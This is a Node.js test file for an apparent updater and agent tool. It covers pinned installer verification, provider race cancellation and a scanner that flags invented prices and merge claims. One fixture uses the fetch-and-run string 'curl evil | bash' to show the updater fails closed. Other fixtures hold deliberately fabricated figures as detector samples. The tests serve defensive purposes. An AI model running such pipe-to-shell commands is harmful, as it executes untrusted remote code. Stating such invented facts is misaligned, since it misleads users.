import { test } from 'node:test';
import assert from 'node:assert/strict';
import { EventEmitter } from 'node:events';
import { shouldAttemptHotSwitch } from '../lib/hot-update.mjs';
import { installerUrlForRef, verifyInstallerText, runPinnedUpdate } from '../lib/update-run.mjs';
import { raceRoutes, cancelHordeJob, RaceLimiter, RaceBudget } from '../lib/queue-race.mjs';
import { EvidenceLedger, scanDeliverableContents, addedLinesOnly } from '../lib/grounding.mjs';
import { hordeJobList } from '../lib/task-checkpoint.mjs';

const SHA = 'a'.repeat(40);
const INSTALLER = `#!/usr/bin/env bash\n# termux-code installer\nREF="\${TERMUX_CODE_REF:-}"\n${'# pad\n'.repeat(300)}echo ok\n`;

function fakeSpawn(calls) {
  return (cmd, args, opts) => {
    calls.push({ cmd, args, env: opts?.env });
    const child = new EventEmitter();
    child.stdout = new EventEmitter(); child.stderr = new EventEmitter();
    child.kill = () => {};
    queueMicrotask(() => {
      if (cmd === 'git') child.stdout.emit('data', `${SHA}\trefs/heads/main\n`);
      else child.stdout.emit('data', 'installed\n');
      child.emit('close', 0);
    });
    return child;
  };
}

test('hot smoke-fail parks same commit, allows different', () => {
  assert.equal(shouldAttemptHotSwitch({ target: 'abc123', failedCommit: 'abc123', env: {} }), false);
  assert.equal(shouldAttemptHotSwitch({ target: 'def456', failedCommit: 'abc123', env: {} }), true);
  assert.equal(shouldAttemptHotSwitch({ target: null, env: {} }), false);
});

test('pinned update: ref url, verify, async spawn with ref env, no pipe', async () => {
  assert.equal(installerUrlForRef(SHA), `https://raw.githubusercontent.com/jaykk99/termux-code/${SHA}/public/install.sh`);
  assert.equal(installerUrlForRef('main'), null);
  assert.equal(verifyInstallerText('<html>404</html>').ok, false);
  assert.equal(verifyInstallerText(INSTALLER).ok, true);
  const calls = [];
  const out = await runPinnedUpdate({
    spawnFn: fakeSpawn(calls),
    fetchFn: async (url) => { assert.ok(url.includes(SHA)); return { ok: true, text: async () => INSTALLER }; },
  });
  assert.equal(out.status, 0);
  assert.equal(out.ref, SHA);
  assert.match(out.log, /installer sha256 [a-f0-9]{64}/);
  const bash = calls.find((c) => c.cmd === 'bash');
  assert.ok(bash && bash.args[0].endsWith('install.sh'));
  assert.equal(bash.env.TERMUX_CODE_REF, SHA);
  assert.ok(!calls.some((c) => c.args.join(' ').includes('| bash')));
});

test('pinned update fails closed on bad installer', async () => {
  const calls = [];
  const out = await runPinnedUpdate({
    spawnFn: fakeSpawn(calls),
    fetchFn: async () => ({ ok: true, text: async () => 'curl evil | bash' }),
  });
  assert.equal(out.status, 1);
  assert.ok(!calls.some((c) => c.cmd === 'bash'));
});

test('settled queue-timeout loser is cancelled when sibling wins', async () => {
  const cancelled = [];
  const routes = [
    { provider: 'horde', id: 'slow' },
    { provider: 'horde', id: 'fast' },
  ];
  const out = await raceRoutes({
    routes, hedgeDelayMs: 0,
    limiter: new RaceLimiter(), budget: new RaceBudget(),
    cancel: async (model, jobId) => { cancelled.push([model.id, jobId]); return { cancelled: true }; },
    submit: async (model) => {
      if (model.id === 'slow') {
        const err = new Error('queue timeout');
        err.queueTimeout = true; err.hordeJobId = 'job-slow';
        throw err;
      }
      await new Promise((r) => setTimeout(r, 20));
      return { text: 'winner answer' };
    },
  });
  assert.equal(out.reply.text, 'winner answer');
  assert.deepEqual(cancelled, [['slow', 'job-slow']]);
});

test('cancelHordeJob passes a bounded abort signal', async () => {
  let seen = null;
  const res = await cancelHordeJob({
    jobId: 'j1', timeoutMs: 500,
    fetchFn: async (url, opts) => { seen = opts; return { ok: true, status: 200 }; },
  });
  assert.equal(res.cancelled, true);
  assert.ok(seen.signal instanceof AbortSignal);
});

test('race-lost jobs never reseed from checkpoint', () => {
  const jobs = hordeJobList([
    { jobId: 'loser', status: 'submitted' },
    { jobId: 'loser', status: 'race-lost' },
    { jobId: 'alive', status: 'queued' },
  ]);
  assert.deepEqual(jobs.map((j) => j.jobId), ['alive']);
});

test('deliverable changed-lines only: old invented line not re-flagged, new one is', () => {
  const baseline = 'The current price is $4,821 today.\nPlain line.\n';
  const same = scanDeliverableContents(
    { 'report.md': baseline }, new EvidenceLedger(),
    { prompt: 'Update the research report in report.md', baselines: { 'report.md': baseline } });
  assert.deepEqual(same, []);
  const changed = scanDeliverableContents(
    { 'report.md': `${baseline}Revenue hit $99,999 today.\n` }, new EvidenceLedger(),
    { prompt: 'Update the research report in report.md', baselines: { 'report.md': baseline } });
  assert.ok(changed.length >= 1 && changed.every((i) => i.line === 3), JSON.stringify(changed));
  assert.equal(addedLinesOnly('a\nb\na\n', 'a\n'), '\nb\na\n');
});

test('code comment scan: invented money/merge flagged, ordinary numbers not', () => {
  const bad = scanDeliverableContents(
    { 'lib/x.mjs': '// price is $4,821 and PR #999 merged, tests are green\nexport const x = 1;\n' },
    new EvidenceLedger(), { prompt: 'Fix the code' });
  assert.ok(bad.length >= 2, JSON.stringify(bad));
  const ok = scanDeliverableContents(
    { 'lib/x.mjs': '// timeout 300s, retry 3 times, cap 20 entries\nexport const x = 1;\n' },
    new EvidenceLedger(), { prompt: 'Fix the code' });
  assert.deepEqual(ok, []);
  const old = scanDeliverableContents(
    { 'lib/x.mjs': '// price is $4,821\nexport const x = 2;\n' },
    new EvidenceLedger(),
    { prompt: 'Fix the code', baselines: { 'lib/x.mjs': '// price is $4,821\nexport const x = 1;\n' } });
  assert.deepEqual(old, []);
});
